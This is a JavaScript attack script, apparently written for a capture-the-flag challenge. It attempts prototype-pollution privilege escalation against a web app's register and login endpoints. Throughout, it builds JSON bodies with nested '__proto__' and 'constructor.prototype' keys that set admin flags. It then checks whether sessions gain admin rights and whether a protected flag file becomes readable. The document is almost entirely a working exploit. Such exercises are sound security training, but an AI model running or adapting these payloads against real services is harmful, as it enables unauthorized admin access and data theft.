import { req } from './cli.mjs';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 80);
const rnd = () => 'z' + Math.random().toString(36).slice(2, 9);
const PW = 'Passw0rd!';

// raw JSON so that __proto__ stays an own key on the wire
const raw = (path, text, sid) => req(path, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: text, sid });
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

async function probe(label, text, path = '/api/register') {
  const r = await raw(path, text);
  const sid = sidOf(r);
  let me = '-', cos = '-', meT = '';
  if (sid) {
    const m = await req('/api/me', { sid }); me = m.status; meT = m.text;
    const c = await req(P, { sid }); cos = c.status + '/' + code(c.text);
  }
  console.log(String(r.status).padEnd(4), label.padEnd(46), '|', r.text.slice(0, 40).padEnd(42), '| me:', String(me).padEnd(4), meT.slice(0, 46).padEnd(48), '| cos:', cos);
  return { r, sid, meT };
}

console.log('=== 0. baseline ===');
const B0 = rnd();
const base = await probe('fresh ' + B0, JSON.stringify({ username: B0, password: PW }));

console.log('\n=== 1. which keys are rejected (shallow blacklist?) ===');
for (const k of ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty', 'a', 'role', 'nonexistentkey'])
  await probe('key=' + k, `{"username":"${rnd()}","password":"${PW}","${k}":{"x":1}}`);

console.log('\n=== 2. nested pollution (lodash-merge style) ===');
const pay = {
  role: 'admin', isAdmin: true, is_admin: true, admin: true, isadmin: true,
  privilege: 'admin', username: 'admin', user: 'admin', superuser: true,
};
const nested = [
  ['a.__proto__', JSON.stringify({ username: rnd(), password: PW, a: { __proto__: pay } }).replace('"a":{', '"a":{"__proto__":' + JSON.stringify(pay) + ',"_":{')],
];
// build manually to be sure
const bodies = [
  ['a.__proto__', `{"username":"${rnd()}","password":"${PW}","a":{"__proto__":${JSON.stringify(pay)}}}`],
  ['a.b.__proto__', `{"username":"${rnd()}","password":"${PW}","a":{"b":{"__proto__":${JSON.stringify(pay)}}}}`],
  ['arr[0].__proto__', `{"username":"${rnd()}","password":"${PW}","a":[{"__proto__":${JSON.stringify(pay)}}]}`],
  ['constructor.prototype', `{"username":"${rnd()}","password":"${PW}","a":{"constructor":{"prototype":${JSON.stringify(pay)}}}}`],
  ['a.constructor.prototype', `{"username":"${rnd()}","password":"${PW}","a":{"b":{"constructor":{"prototype":${JSON.stringify(pay)}}}}}`],
  ['profile.__proto__', `{"username":"${rnd()}","password":"${PW}","profile":{"__proto__":${JSON.stringify(pay)}}}`],
  ['meta.__proto__', `{"username":"${rnd()}","password":"${PW}","meta":{"__proto__":${JSON.stringify(pay)}}}`],
];
for (const [n, b] of bodies) await probe(n, b);

console.log('\n=== 3. did any pre-existing session flip? ===');
console.log('  base me :', (await req('/api/me', { sid: base.sid })).text);
console.log('  base cos:', code((await req(P, { sid: base.sid })).text));
console.log('  fresh me:', (await probe('post-pollution fresh', JSON.stringify({ username: rnd(), password: PW }))).meT);

console.log('\n=== 4. pollution on LOGIN ===');
const L = rnd();
await probe('create ' + L, JSON.stringify({ username: L, password: PW }));
for (const [n, b] of [
  ['login a.__proto__', `{"username":"${L}","password":"${PW}","a":{"__proto__":${JSON.stringify(pay)}}}`],
  ['login constructor.prototype', `{"username":"${L}","password":"${PW}","a":{"constructor":{"prototype":${JSON.stringify(pay)}}}}`],
]) await probe(n, b, '/api/login');

console.log('\n=== 5. can polluted proto be observed? (keys echo) ===');
const chk = await req('/api/me', { sid: base.sid });
console.log('  me:', chk.text);
const chk2 = await req('/api/posts?page_id=MQ==', { sid: base.sid });
console.log('  posts:', chk2.text.slice(0, 200));
